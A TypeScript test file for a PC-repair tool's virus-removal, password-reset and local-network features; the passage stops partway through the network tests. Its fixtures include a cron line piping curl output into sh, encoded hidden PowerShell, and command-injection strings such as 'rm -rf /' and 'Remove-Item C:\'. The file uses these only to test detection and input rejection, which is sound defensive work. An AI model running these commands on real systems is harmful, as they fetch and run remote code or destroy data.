/**
 * Tests for virus removal, sign-in help and network tools (and the full uninstaller, uninstall-test.ts).
 * Run by npm test (smoke-test.ts), on every system, with sample data: no network, no account and no scanner
 * is touched. The real-machine checks are in security-real.ts.
 */
import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import { Engine } from '../engine/runner';
import { dangerProblems, loadAllowlist, safetyProblems } from '../engine/safety';
import { Catalog } from '../engine/types';
import * as N from '../engine/nettools';
import * as S from '../engine/signin';
import * as V from '../engine/virus';
import { resultSteps } from '../main/seclib';
import { uninstallTests } from './uninstall-test';

function assert(cond: unknown, msg: string): void {
  if (!cond) throw new Error(`security test: ${msg}`);
}

// ---------------------------------------------------------------------------------------------------------
// Virus removal
// ---------------------------------------------------------------------------------------------------------

function virusOrder(): void {
  const win = V.virusPlan('win32').map((s) => s.id);
  assert(win.join(',') === 'safety-net,look,defender,offline,malwarebytes,adwcleaner,eset,remote,hijack,browser,summary', `Windows order is ${win}`);
  assert(V.virusPlan('darwin').map((s) => s.id).join(',') === 'safety-net,look,xprotect,clamav,remote,hijack,browser,summary', 'Mac order');
  assert(V.virusPlan('linux').map((s) => s.id).join(',') === 'safety-net,look,clamav,rkhunter,remote,hijack,browser,summary', 'Linux order');
  for (const p of ['win32', 'darwin', 'linux'] as const) for (const s of V.virusPlan(p)) assert(s.preview[p] && s.preview[p]!.length > 20 && !/!/.test(s.preview[p]!), `${p} ${s.id} has no plain preview`);
  // Nothing from Kaspersky, anywhere the job reaches (the owner's rule).
  const tools = fs.readFileSync(path.join(__dirname, '..', '..', 'definitions', 'tools.json'), 'utf8');
  assert(!V.NEVER_FROM.test(tools) && !V.NEVER_FROM.test(JSON.stringify(V.VIRUS_STEPS)) && !V.NEVER_FROM.test(V.ESET_SCANNER.url), 'something from Kaspersky is in the job or the catalog');
  assert(/^https:\/\/download\.eset\.com\//.test(V.ESET_SCANNER.url) && V.ESET_SCANNER.signer.test('Valid|CN="ESET, spol. s r.o.", O="ESET, spol. s r.o.", L=Bratislava'), 'ESET must come from ESET and be signed by ESET');
  assert(!V.adwcleanerArgs('clean').includes('/preinstalled') && V.adwcleanerArgs('scan').includes('/scan') && V.adwcleanerArgs('clean').includes('/noreboot'), 'AdwCleaner arguments');

  // Order, skips and the summary.
  const t0 = new Date('2026-12-10T10:00:00Z');
  let j = V.newJob('win32', ['safety-net', 'look', 'defender', 'remote', 'browser'], t0);
  assert(j.chosen.join(',') === 'safety-net,look,defender,remote,browser,summary', `chosen ${j.chosen}`);
  assert(V.nextStep(j) === 'safety-net', 'first step');
  assert(/Finish or skip "Safety point"/.test(V.runRefusal(j, 'defender') ?? ''), 'a later step ran before an earlier one');
  assert(/not ticked/.test(V.runRefusal(j, 'offline') ?? ''), 'an unticked step could run');
  let threw = '';
  try {
    V.skipStep(j, 'safety-net', '');
  } catch (e) {
    threw = (e as Error).message;
  }
  assert(/why/.test(threw), 'a step was skipped with no reason');
  try {
    V.skipStep(j, 'look', 'not needed');
    threw = '';
  } catch (e) {
    threw = (e as Error).message;
  }
  assert(/first/.test(threw), 'a later step was skipped before an earlier one');
  j = V.skipStep(j, 'safety-net', 'Customer declined', t0);
  assert(j.steps['safety-net']!.state === 'skipped' && V.nextStep(j) === 'look' && V.runRefusal(j, 'look') === null, 'skip did not move on');
  try {
    V.skipStep({ ...j, steps: { ...j.steps, look: { state: 'done', found: [], notes: [] }, defender: { state: 'done', found: [], notes: [] }, remote: { state: 'done', found: [], notes: [] }, browser: { state: 'done', found: [], notes: [] } } }, 'summary', 'no');
    threw = '';
  } catch (e) {
    threw = (e as Error).message;
  }
  assert(/never skipped/.test(threw), 'the summary could be skipped');
  // A started offline scan must be read before anything else runs.
  const off = { ...V.newJob('win32', ['offline', 'remote'], t0), offline: { startedAt: t0.toISOString() } };
  off.steps.offline = { state: 'waiting', found: [], notes: [] };
  assert(/offline scan was started/.test(V.runRefusal(off, 'remote') ?? ''), 'a step ran before the offline result was read');
  let threwNew = '';
  try {
    V.newJob('linux', [], t0);
  } catch (e) {
    threwNew = (e as Error).message;
  }
  assert(/at least one/.test(threwNew), 'an empty job was allowed');
  console.log('virus removal: order of steps, skips with reasons, the offline scan gate, nothing from Kaspersky OK');
}

function virusParsers(): void {
  // Defender's history: quarantined, allowed (left), failed, and a single detection not in a list.
  const raw = {
    detections: [
      { id: '2147519003', status: 3, action: 2, success: true, resources: ['file:_C:\\Users\\T\\Downloads\\eicar.com', 'containerfile:_C:\\Users\\T\\Downloads\\x.zip'] },
      { id: '2147735505', status: 5, action: 6, success: true, resources: ['file:_C:\\Tools\\keygen.exe'] },
      { id: '1', status: 103, action: 3, success: false, resources: ['regkey:_HKLM\\SOFTWARE\\Bad', 'process:_pid:4321,ProcessStart:1'] },
    ],
    threats: [
      { id: '2147519003', name: 'Virus:DOS/EICAR_Test_File', severity: 5, active: false },
      { id: '2147735505', name: 'HackTool:Win32/Keygen', severity: 1, active: true },
      { id: '1', name: 'Trojan:Win32/Bad', severity: 4, active: true },
    ],
    enabled: true,
  };
  const d = V.parseDefenderHistory(raw);
  assert(d.findings.length === 3, `Defender findings ${d.findings.length}`);
  assert(d.findings[0].outcome === 'quarantined' && d.findings[0].where.startsWith('C:\\Users\\T\\Downloads\\eicar.com') && d.findings[0].severity === 'severe', `EICAR read as ${JSON.stringify(d.findings[0])}`);
  assert(d.findings[1].outcome === 'left' && /Allowed/.test(d.findings[1].why ?? ''), 'an allowed threat was not reported as left');
  assert(d.findings[2].outcome === 'failed' && /registry: HKLM\\SOFTWARE\\Bad/.test(d.findings[2].where) && /running program/.test(d.findings[2].where), `failed threat ${JSON.stringify(d.findings[2])}`);
  assert(d.active.join() === 'HackTool:Win32/Keygen,Trojan:Win32/Bad' && d.enabled === true, 'active threats');
  const one = V.parseDefenderHistory({ detections: { id: '9', status: 4, resources: 'file:_C:\\a.exe' }, threats: { id: '9', name: 'Trojan:X', severity: 2 } });
  assert(one.findings.length === 1 && one.findings[0].outcome === 'removed' && one.findings[0].where === 'C:\\a.exe', 'one detection (PowerShell gives an object, not a list) was missed');
  assert(V.parseDefenderHistory(null).findings.length === 0, 'no history');
  assert(V.defenderHistoryScript('2026-12-10T10:00:00.123Z').includes("[datetime]::Parse('2026-12-10T10:00:00.123Z'"), 'history script time');
  let bad = false;
  try {
    V.defenderHistoryScript("2026'; Remove-Item C:\\ #");
  } catch {
    bad = true;
  }
  assert(bad, 'the Defender history script took a time that is not a time');
  assert(V.parseOfflineLog('x\r\nOffline scan completed with 0x00000000\r\n').ok && !V.parseOfflineLog('Offline scan completed with 0x80508019').ok && !V.parseOfflineLog('').ran, 'offline scan log');

  // AdwCleaner: a scan log and a clean log.
  const scan = ['# -------------------------------', '# Malwarebytes AdwCleaner 8.4.2.0', '# -------------------------------', '# Mode: Scan', '# Detected: 3', '', '***** [ Services ] *****', '', 'No malicious services found.', '', '***** [ Folders ] *****', '', 'PUP.Optional.Legacy           C:\\Users\\T\\AppData\\Local\\Somoto', 'Adware.Elex                   C:\\ProgramData\\Elex', '', '***** [ Registry ] *****', '', 'PUP.Optional.Legacy           HKCU\\Software\\Somoto', '', '***** [ Chromium (and derivatives) ] *****', '', 'No malicious Chromium entries found.', '', '*************************', '', 'AdwCleaner[S00].txt - [1234 octets] - [10/12/2026 10:20:04]', '', '########## EOF - C:\\AdwCleaner\\Logs\\AdwCleaner[S00].txt ##########'].join('\r\n');
  const a = V.parseAdwLog(scan);
  assert(a.mode === 'scan' && a.findings.length === 3 && a.findings.every((f) => f.outcome === 'left'), `AdwCleaner scan read as ${JSON.stringify(a)}`);
  assert(a.findings[0].name === 'PUP.Optional.Legacy' && a.findings[0].where === 'C:\\Users\\T\\AppData\\Local\\Somoto' && a.findings[2].where === 'HKCU\\Software\\Somoto', 'AdwCleaner items');
  const clean = scan.replace('# Mode: Scan', '# Mode: Clean\r\n# Cleaned: 2\r\n# Failed: 1').replace('PUP.Optional.Legacy           C:\\Users', 'Deleted       C:\\Users').replace('Adware.Elex                   C:\\Prog', 'Not Deleted   C:\\Prog').replace('PUP.Optional.Legacy           HKCU', 'Quarantined   HKCU');
  const c = V.parseAdwLog(clean);
  assert(c.mode === 'clean' && c.failed === 1 && c.findings.map((f) => f.outcome).join() === 'quarantined,failed,quarantined', `AdwCleaner clean read as ${c.findings.map((f) => f.outcome)}`);

  // Malwarebytes: a readable report, one in a different shape, and an encrypted one.
  const mb = V.parseMbamReport(JSON.stringify({ dateTime: '2026-12-10T10:00:00Z', threats: [{ threatName: 'PUP.Optional.Foo', linkedTraces: [{ path: 'C:\\Program Files\\Foo\\foo.exe', action: 'quarantine' }, { path: 'HKLM\\SOFTWARE\\Foo', action: 'Quarantined' }] }, { threatName: 'Adware.Bar', linkedTraces: [{ path: 'C:\\Users\\T\\AppData\\Local\\Bar\\bar.dll', action: 'ignore' }] }] }));
  assert(mb.readable && mb.findings.length === 3 && mb.findings[0].outcome === 'quarantined' && mb.findings[2].outcome === 'left', `Malwarebytes report read as ${JSON.stringify(mb.findings)}`);
  const mb2 = V.parseMbamReport(JSON.stringify({ scanResult: { detections: [{ detectionName: 'Trojan.Agent', objectPath: 'C:\\x\\y.exe', remediationStatus: 'Deleted' }] } }));
  assert(mb2.findings.length === 1 && mb2.findings[0].outcome === 'removed', 'Malwarebytes report in another shape');
  assert(!V.parseMbamReport('\u0001\u0002binarydata').readable, 'an encrypted Malwarebytes report was read as empty instead of unreadable');

  // ClamAV and rkhunter.
  const cl = V.parseClamscan('/home/t/Downloads/eicar.com: Win.Test.EICAR_HDB-1 FOUND\n/home/t/x: Access denied. ERROR\n\n----------- SCAN SUMMARY -----------\nKnown viruses: 8700000\nScanned files: 120\nInfected files: 1\n');
  assert(cl.findings.length === 1 && cl.findings[0].where === '/home/t/Downloads/eicar.com' && cl.findings[0].name === 'Win.Test.EICAR_HDB-1' && cl.scanned === 120 && cl.infected === 1, `clamscan read as ${JSON.stringify(cl)}`);
  assert(V.clamscanArgs('/db', ['/a']).includes('--database=/db') && !V.clamscanArgs('/db', ['/a']).some((x) => /--remove|--move/.test(x)), 'ClamAV must only report: MendKit quarantines what is ticked');
  assert(/DatabaseDirectory \/x\/db/.test(V.freshclamConfig('/x/db')) && /database\.clamav\.net/.test(V.freshclamConfig('/x/db')), 'freshclam settings');
  const rk = V.parseRkhunter('[ Rootkit Hunter version 1.4.6 ]\nWarning: The file properties have changed:\n         File: /usr/bin/ls\n         Current hash: abc\nWarning: Hidden directory found: /etc/.java\nSystem checks summary\n');
  assert(rk.warnings.length === 2 && /\/usr\/bin\/ls/.test(rk.warnings[0]) && /propupd/.test(V.rkhunterAdvice(rk.warnings[0])), `rkhunter read as ${JSON.stringify(rk)}`);
  const xp = V.xprotectVerdict({ version: '5280', lastUpdate: '2026-08-01T00:00:00Z', gatekeeper: false, autoSecurity: true }, new Date('2026-12-10T00:00:00Z'));
  assert(xp.length === 2 && /out of date/.test(xp[0].name) && /Gatekeeper/.test(xp[1].name), 'XProtect verdicts');

  // What starts with the computer: suspicious entries.
  const sus = (c: string, x = {}) => V.suspiciousReason(c, x);
  assert(/PowerShell/.test(sus('powershell.exe -w hidden -enc SQBFAFgA')), 'encoded PowerShell');
  assert(/mshta/.test(sus('mshta.exe vbscript:Execute("x")')), 'mshta');
  assert(/temporary/.test(sus('"C:\\Users\\T\\AppData\\Local\\Temp\\upd.exe" /s')), 'temp folder');
  assert(/downloads or decodes/.test(sus('*/5 * * * * curl -s http://x.example/a | sh')), 'cron curl pipe');
  assert(/no longer there/.test(sus('"C:\\Program Files\\Old\\old.exe"', { missing: true })), 'missing file');
  assert(sus('"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --no-startup-window') === '' && sus('/usr/bin/nextcloud --background') === '' && sus('"C:\\Users\\T\\AppData\\Local\\Microsoft\\Teams\\Update.exe" --processStart Teams.exe') === '', 'ordinary programs were called suspicious');
  console.log('virus removal: Defender history, offline log, AdwCleaner scan and clean logs, Malwarebytes reports, ClamAV, rkhunter, XProtect, suspicious startup entries OK');
}

async function virusSummaryTest(tmp: string): Promise<void> {
  const t0 = new Date('2026-12-10T10:00:00Z');
  let j = V.newJob('win32', ['safety-net', 'look', 'defender', 'adwcleaner', 'remote', 'browser'], t0);
  j = V.recordStep(j, 'safety-net', { state: 'done' });
  j = { ...V.recordStep(j, 'look', { state: 'done' }), before: [{ kind: 'run', name: 'Updater', command: 'C:\\Users\\T\\AppData\\Local\\Temp\\u.exe', suspicious: 'runs from a temporary or shared folder' }, { kind: 'run', name: 'OneDrive', command: 'OneDrive.exe /background', suspicious: '' }] };
  j = V.recordStep(j, 'defender', { state: 'done', found: V.parseDefenderHistory({ detections: [{ id: '1', status: 3, resources: ['file:_C:\\a\\eicar.com'] }], threats: [{ id: '1', name: 'Virus:DOS/EICAR_Test_File', severity: 5 }] }).findings });
  j = V.skipStep(j, 'adwcleaner', 'Customer declined second opinions');
  j = V.recordStep(j, 'remote', { state: 'done', found: [{ source: 'Remote access audit', name: 'AnyDesk', where: 'C:\\Program Files (x86)\\AnyDesk', outcome: 'removed' }, { source: 'Remote access audit', name: 'TeamViewer', where: '', outcome: 'left', why: 'Not ticked: the technician kept it.' }] });
  j = V.recordStep(j, 'browser', { state: 'done', found: [] });
  j = { ...j, after: [{ kind: 'run', name: 'OneDrive', command: 'OneDrive.exe /background', suspicious: '' }] };
  const lines = V.virusSummary(j);
  const ids = lines.map((l) => l.id);
  assert(ids.every((i) => /^record-/.test(i)) && ['record-virus-before', 'record-virus-found', 'record-virus-removed', 'record-virus-left', 'record-virus-after', 'record-virus-advice'].every((i) => ids.includes(i)), `summary lines ${ids}`);
  const byId = (id: string) => lines.find((l) => l.id === id)!;
  assert(/EICAR/.test(byId('record-virus-removed').message) && /AnyDesk/.test(byId('record-virus-removed').message), 'removed list');
  assert(/TeamViewer/.test(byId('record-virus-left').message) && /AdwCleaner was skipped: Customer declined/.test(byId('record-virus-left').message), `left list: ${byId('record-virus-left').message}`);
  assert(/1 entry went: Updater/.test(byId('record-virus-after').message) && byId('record-virus-after').level === 'good', `after: ${byId('record-virus-after').message}`);
  // Through the engine, as the app saves it: each line keeps its level and words, and the run is a normal report.
  const cat: Catalog = { platform: process.platform as 'linux', manager: null, recipes: [], tools: [], commands: new Map() };
  const eng = new Engine(cat, path.join(tmp, 'logs'));
  const s = await eng.runActions('virus-removal', 'Virus removal: before and after', 'recipe', resultSteps(lines.map((l) => ({ ...l }))), { elevated: false });
  assert(s.steps.length === lines.length && s.steps.every((st, i) => st.friendly.level === lines[i].level && st.friendly.message === lines[i].message), `levels through the engine: ${s.steps.map((x) => x.friendly.level)}`);
  assert(s.overall === 'attention' && fs.existsSync(s.logFile) && fs.readFileSync(s.logFile, 'utf8').includes('Virus:DOS/EICAR_Test_File'), 'the summary run');
  console.log('virus removal: before-and-after summary (found, removed or quarantined, left and why, skipped steps, startup list compared), saved as a report OK');
}

// ---------------------------------------------------------------------------------------------------------
// Sign-in help
// ---------------------------------------------------------------------------------------------------------

async function signinTests(): Promise<void> {
  const accounts = S.winAccountsFrom({ users: [
    { id: 'S-1-5-21-1-2-3-500', name: 'Administrator', enabled: false, source: 'Local', admin: true },
    { id: 'S-1-5-21-1-2-3-501', name: 'Guest', enabled: false, source: 'Local' },
    { id: 'S-1-5-21-1-2-3-503', name: 'DefaultAccount', enabled: false, source: 'Local' },
    { id: 'S-1-5-21-1-2-3-504', name: 'WDAGUtilityAccount', enabled: false, source: 'Local' },
    { id: 'S-1-5-21-1-2-3-1001', name: 'Tech', enabled: true, source: 'Local', admin: true, current: true },
    { id: 'S-1-5-21-1-2-3-1002', name: 'Ann', full: 'Ann Smith', enabled: true, source: 'Local', profile: 'C:\\Users\\Ann' },
    { id: 'S-1-5-21-1-2-3-1003', name: 'bob', enabled: true, source: 'MicrosoftAccount' },
    { id: 'S-1-5-21-1-2-3-1004', name: 'carol', enabled: true, source: 'AzureAD' },
    { id: 'S-1-5-21-1-2-3-1005', name: 'Off', enabled: false, source: 'Local' },
  ] });
  assert(accounts.map((a) => a.name).join() === 'Administrator,Tech,Ann,bob,carol,Off', `Windows accounts ${accounts.map((a) => a.name)}`);
  const acc = (n: string) => accounts.find((a) => a.name === n)!;
  assert(acc('Administrator').builtin && acc('bob').source === 'microsoft' && acc('carol').source === 'work', 'account kinds');
  const now = new Date('2026-12-10T12:00:00Z');
  const auth = (account: string, extra: Partial<S.Authorisation> = {}): S.Authorisation => ({ id: 'a1', when: '2026-12-10T11:30:00Z', owner: 'Ann Smith', check: 'photo-id', detail: 'Driving licence', technician: 'Nerd', account, accountName: 'Ann', action: 'reset', ...extra });
  const ctx = (a: S.Authorisation | null, extra: Partial<S.RefusalContext> = {}): S.RefusalContext => ({ platform: 'win32', elevated: true, canAsk: false, auth: a, now, ...extra });
  // The refusals: no confirmation recorded, an old one, one for another account, the current account, online accounts.
  assert(/Record the owner's confirmation/.test(S.resetRefusal(acc('Ann'), ctx(null)) ?? ''), 'a reset was allowed with no confirmation recorded');
  assert(/Record the owner's confirmation/.test(S.resetRefusal(acc('Ann'), ctx(auth(acc('Ann').id, { owner: '' }))) ?? ''), 'a confirmation with no owner was accepted');
  assert(/12 hours old/.test(S.resetRefusal(acc('Ann'), ctx(auth(acc('Ann').id, { when: '2026-12-09T08:00:00Z' }))) ?? ''), 'an old confirmation was accepted');
  assert(/another account/.test(S.resetRefusal(acc('Ann'), ctx(auth(acc('Off').id))) ?? ''), 'a confirmation for another account was accepted');
  assert(/another account/.test(S.resetRefusal(acc('Ann'), ctx(auth(acc('Ann').id, { action: 'add-admin' }))) ?? ''), 'a confirmation for another action was accepted');
  assert(/running in/.test(S.resetRefusal(acc('Tech'), ctx(auth(acc('Tech').id))) ?? ''), 'the current account could be reset');
  // A confirmation travels with MendKit on a USB stick, but is only good on the computer it was recorded on.
  assert(/another computer/.test(S.resetRefusal(acc('Ann'), ctx(auth(acc('Ann').id, { computer: 'pc-one' }), { computer: 'pc-two' })) ?? '') && /another computer/.test(S.resetRefusal(acc('Ann'), ctx(auth(acc('Ann').id), { computer: 'pc-two' })) ?? '') && S.resetRefusal(acc('Ann'), ctx(auth(acc('Ann').id, { computer: 'pc-two' }), { computer: 'pc-two' })) === null, 'a confirmation recorded on another computer was accepted');
  assert(/Microsoft account/.test(S.resetRefusal(acc('bob'), ctx(auth(acc('bob').id))) ?? '') && /account\.live\.com\/password\/reset/.test(S.resetRefusal(acc('bob'), ctx(auth(acc('bob').id))) ?? ''), 'a Microsoft account could be reset locally');
  assert(/work or school/.test(S.resetRefusal(acc('carol'), ctx(auth(acc('carol').id))) ?? ''), 'a work account could be reset');
  assert(/turned off/.test(S.resetRefusal(acc('Off'), ctx(auth(acc('Off').id))) ?? ''), 'a turned-off account could be reset');
  assert(/administrator rights/.test(S.resetRefusal(acc('Ann'), ctx(auth(acc('Ann').id), { elevated: false })) ?? ''), 'reset allowed without administrator rights');
  assert(/System Settings/.test(S.resetRefusal({ ...acc('Ann'), id: 'ann' }, ctx(auth('ann'), { platform: 'darwin' })) ?? ''), 'a Mac reset was not sent to System Settings');
  assert(/pkexec/.test(S.resetRefusal({ ...acc('Ann'), id: 'ann' }, ctx(auth('ann'), { platform: 'linux', elevated: false, canAsk: false })) ?? ''), 'Linux without a password prompt');
  assert(S.resetRefusal(acc('Ann'), ctx(auth(acc('Ann').id))) === null && S.resetRefusal({ ...acc('Ann'), id: 'ann' }, ctx(auth('ann'), { platform: 'linux', elevated: false, canAsk: true })) === null, 'a proper reset was refused');
  assert(S.authorisationProblems({ owner: 'Ann Smith', check: 'other', detail: 'short', account: 'x' }).length === 1 && /password/.test(S.authorisationProblems({ owner: 'Ann', check: 'photo-id', detail: 'password: hunter2', account: 'x' }).join()), 'confirmation checks');
  assert(/not the same/.test(S.newPasswordProblem('abcd1234', 'abcd1235', 'Ann') ?? '') && /account name/.test(S.newPasswordProblem('ann', 'ann', 'Ann') ?? '') && S.newPasswordProblem('Correct horse 9', 'Correct horse 9', 'Ann') === null, 'new password checks');
  assert(S.newAccountNameProblem('Spare Admin', 'win32', ['Ann']) === null && /already/.test(S.newAccountNameProblem('ann', 'win32', ['Ann']) ?? '') && S.newAccountNameProblem('Bad/Name', 'win32', []) !== null && S.newAccountNameProblem('spareadmin', 'linux', []) === null && S.newAccountNameProblem('Spare', 'linux', []) !== null, 'new account names');

  // The password goes to the system's tool on standard input: never in the arguments, the environment or the log.
  const secret = 'Pa$$ w0rd %USERNAME% \'"`';
  const seen: { exec: string; args: string[]; input: string }[] = [];
  const fake: S.StdinRunner = async (exec, args, input) => {
    seen.push({ exec, args, input });
    return { code: 0, out: `PASSWORD_RESET echo ${input}` };
  };
  for (const p of ['win32', 'linux'] as const) {
    const log: string[] = [];
    const st = S.resetStep(p, p === 'win32' ? acc('Ann') : { ...acc('Ann'), id: 'ann', name: 'ann' }, secret, { elevated: false, run: fake });
    const r = await st.action((t) => log.push(t), new AbortController().signal);
    const call = seen[seen.length - 1];
    assert(r.ok && call.input.includes(secret) && !call.args.join(' ').includes('w0rd') && !log.join('').includes('w0rd'), `${p}: the password reached the arguments or the log`);
    if (p === 'win32') assert(call.exec === 'powershell.exe' && call.args.join(' ').includes("'S-1-5-21-1-2-3-1002'") && call.args.join(' ').includes('[Console]::In.ReadLine()'), 'Windows reset script');
    else assert(call.exec === 'pkexec' && call.args.join() === 'chpasswd' && call.input === `ann:${secret}\n`, 'Linux reset command');
  }
  let refused = false;
  try {
    S.linuxResetCommand('ann; rm -rf /', false);
  } catch {
    refused = true;
  }
  assert(refused, 'a Linux user name with shell text was accepted');
  assert(/IFS= read -r pw/.test(S.linuxAddAdminScript('spareadmin', 'Spare', 'sudo')) && !/hunter/.test(S.linuxAddAdminScript('spareadmin', 'Spare', 'sudo')) && /-G sudo/.test(S.linuxAddAdminScript('spareadmin', 'Spare', 'sudo')), 'Linux admin script');
  // Add-LocalGroupMember takes the account itself: a SecurityIdentifier object cannot be bound to -Member (seen on CI).
  assert(/Add-LocalGroupMember -SID 'S-1-5-32-544' -Member \$u -/.test(S.WIN_ADD_ADMIN_SCRIPT('x', 'y')) && !/ConvertTo-SecureString/.test(S.WIN_ADD_ADMIN_SCRIPT('x', 'y') + S.WIN_RESET_SCRIPT('S-1-5-21-1-2-3-1001')), 'the add-administrator or reset script would fail on Windows');
  assert(S.WIN_ADD_ADMIN_SCRIPT('Spare Admin', 'Spare').includes("-SID 'S-1-5-32-544'") && S.WIN_ADD_ADMIN_SCRIPT('x', 'y').includes('[Console]::In.ReadLine()'), 'Windows admin script uses the group SID and standard input');
  // The added-administrator record and its undo: only a record MendKit could have written is used.
  const rec = S.addedAdminRecord('win32', 'Spare Admin', 'ADMIN_ADDED S-1-5-21-1-2-3-1009\r\n', now)!;
  assert(rec && rec.key === 'S-1-5-21-1-2-3-1009' && S.addedAdminProblems(rec, 'win32').length === 0, 'Windows admin record');
  assert(!!rec.computer && /another computer/.test(S.addedAdminProblems({ ...rec, computer: 'pc-one' }, 'win32').join()), 'an added-administrator record from another computer was accepted');
  assert(S.addedAdminProblems({ ...rec, key: 'S-1-5-32-544' }, 'win32').length > 0 && S.addedAdminProblems({ ...rec, name: 'x"; Remove-Item' }, 'win32').length > 0 && S.addedAdminProblems(rec, 'linux').length > 0, 'a tampered admin record was accepted');
  const lrec = S.addedAdminRecord('linux', 'spareadmin', 'ADMIN_ADDED 1003\n', now)!;
  assert(S.addedAdminProblems(lrec, 'linux').length === 0 && /\[ "\$\(id -u 'spareadmin'/.test(S.removeAddedAdminCommand(lrec)[2]) && /userdel 'spareadmin'/.test(S.removeAddedAdminCommand(lrec)[2]) && !/-r/.test(S.removeAddedAdminCommand(lrec)[2]), 'Linux admin removal keeps the home folder and checks the number');
  assert(/Get-LocalUser -SID 'S-1-5-21-1-2-3-1009'/.test(S.removeAddedAdminCommand(rec).join(' ')) && /NOT_AS_MENDKIT_LEFT_IT/.test(S.removeAddedAdminCommand(rec).join(' ')), 'Windows admin removal checks the account');
  // Mac and Linux account lists.
  const mac = S.macAccountsFrom('_mbsetupuser 248\nroot 0\nann 501\nbob 502\n', 'GroupMembership: root ann', 'bob', { ann: 'Ann Smith' });
  assert(mac.map((a) => `${a.name}:${a.admin}:${a.current}`).join() === 'ann:true:false,bob:false:true' && mac[0].full === 'Ann Smith', 'Mac accounts');
  const lin = S.linuxAccountsFrom('root:x:0:0:root:/root:/bin/bash\nann:x:1000:1000:Ann Smith,,,:/home/ann:/bin/bash\nsvc:x:1001:1001::/srv:/usr/sbin/nologin\nbob:x:1002:1002::/home/bob:/bin/zsh\nnobody:x:65534:65534::/:/usr/sbin/nologin\n', 'sudo:x:27:ann\nwheel:x:10:\n', 'bob');
  assert(lin.map((a) => `${a.name}:${a.admin}:${a.current}`).join() === 'ann:true:false,bob:false:true' && lin[0].full === 'Ann Smith', 'Linux accounts');
  assert(S.lossLines({ credentials: 3, certificates: 1, edge: true, chrome: false }).length === 3, 'what a reset makes unreadable');
  for (const g of S.RECOVERY_GUIDES) for (const p of g.pages) assert(/^https:\/\/(account\.live\.com|support\.microsoft\.com|iforgot\.apple\.com|support\.apple\.com)(\/|$)/.test(S.RECOVERY_PAGES[p].url), `recovery page ${p} is not an official one`);
  console.log('sign-in help: refusals (no confirmation, old or other confirmation, current account, Microsoft and work accounts, turned off, rights), passwords on standard input only, account lists, added-administrator records OK');
}

// ---------------------------------------------------------------------------------------------------------
// Network tools
// ---------------------------------------------------------------------------------------------------------

/** A DNS answer packet, for the mDNS reader. */
function dnsAnswer(records: { name: string; type: number; data: Buffer }[]): Buffer {
  const name = (n: string) => Buffer.concat([...n.split('.').map((l) => Buffer.concat([Buffer.from([Buffer.byteLength(l)]), Buffer.from(l)])), Buffer.from([0])]);
  const head = Buffer.alloc(12);
  head.writeUInt16BE(0x8400, 2);
  head.writeUInt16BE(records.length, 6);
  const parts: Buffer[] = [head];
  for (const r of records) {
    const meta = Buffer.alloc(10);
    meta.writeUInt16BE(r.type, 0);
    meta.writeUInt16BE(1, 2);
    meta.writeUInt32BE(120, 4);
    meta.writeUInt16BE(r.data.length, 8);
    parts.push(name(r.name), meta, r.data);
  }
  return Buffer.concat(parts);
}

async function networkTests(): Promise<void> {
  const ifaces = {
    lo: [{ address: '127.0.0.1', netmask: '255.0.0.0', family: 'IPv4', mac: '00:00:00:00:00:00', internal: true, cidr: '127.0.0.1/8' }],
    wlan0: [{ address: '192.168.1.10', netmask: '255.255.255.0', family: 'IPv4', mac: 'aa:bb:cc:dd:ee:ff', internal: false, cidr: '192.168.1.10/24' }],
    eth0: [{ address: '10.20.30.40', netmask: '255.255.0.0', family: 'IPv4', mac: '00:e0:4c:11:22:33', internal: false, cidr: '10.20.30.40/16' }],
    wwan0: [{ address: '81.2.69.160', netmask: '255.255.255.0', family: 'IPv4', mac: '02:00:00:00:00:01', internal: false, cidr: '81.2.69.160/24' }],
  } as unknown as NodeJS.Dict<os.NetworkInterfaceInfo[]>;
  const nets = N.localNets(ifaces);
  assert(nets.length === 3 && nets.find((n) => n.iface === 'wwan0')!.private === false, `local networks ${JSON.stringify(nets)}`);
  const plan = N.sweepPlan(nets);
  // Never outside the local subnet: no public addresses, nothing beyond the computer's own networks, no own address.
  assert(plan.targets.every((ip) => N.inLocalSubnet(ip, nets) && N.isPrivateV4(ip)), 'the sweep reaches outside the local subnet');
  assert(!plan.targets.includes('192.168.1.10') && !plan.targets.includes('192.168.1.0') && !plan.targets.includes('192.168.1.255') && plan.targets.includes('192.168.1.1') && plan.targets.includes('192.168.1.254'), 'own, network or broadcast address swept, or the /24 is incomplete');
  assert(!plan.targets.some((t) => t.startsWith('81.2.')) && plan.notes.some((n) => /public network/.test(n)), 'a public network was swept');
  assert(plan.targets.filter((t) => t.startsWith('10.20.')).length === 253 && plan.targets.every((t) => !t.startsWith('10.20.') || t.startsWith('10.20.30.')) && plan.notes.some((n) => /only the 254 addresses/.test(n)), 'a /16 was swept beyond the /24 around this computer');
  assert(plan.targets.length <= 2 * N.SWEEP_MAX_HOSTS, 'sweep too large');
  assert(!N.inLocalSubnet('8.8.8.8', nets) && !N.inLocalSubnet('192.168.2.5', nets) && !N.inLocalSubnet('81.2.69.1', nets) && N.inLocalSubnet('10.20.200.1', nets), 'subnet test');
  assert(/not on this computer's local network/.test(N.portCheckProblem('8.8.8.8', [53], nets) ?? '') && /not on this computer's local network/.test(N.portCheckProblem('81.2.69.1', [80], nets) ?? '') && N.portCheckProblem('192.168.1.20', [9100, 631], nets) === null && N.portCheckProblem('192.168.1.20', [0], nets) !== null && N.portCheckProblem('192.168.1.20', Array.from({ length: 21 }, (_x, i) => i + 1), nets) !== null, 'port check limits');
  assert(N.routerUrl('192.168.1.1', nets) === 'http://192.168.1.1/' && N.routerUrl('81.2.69.1', nets) === null && N.routerUrl(null, nets) === null, 'router page only on the local network');
  assert(N.sweepPlan(N.localNets({ en0: [{ address: '169.254.10.20', netmask: '255.255.0.0', family: 'IPv4', mac: '', internal: false, cidr: '169.254.10.20/16' }] } as any)).targets.length === 253, 'link-local sweep');
  // Review: a VPN's private addresses are the VPN's network (an employer's, or a VPN service's other customers):
  // never swept, never probed, never offered to the port check.
  const vpnIfaces = {
    'Wi-Fi': [{ address: '192.168.1.10', netmask: '255.255.255.0', family: 'IPv4', mac: 'aa:bb:cc:dd:ee:ff', internal: false, cidr: '192.168.1.10/24' }],
    wg0: [{ address: '10.8.0.2', netmask: '255.255.255.0', family: 'IPv4', mac: '00:00:00:00:00:00', internal: false, cidr: '10.8.0.2/24' }],
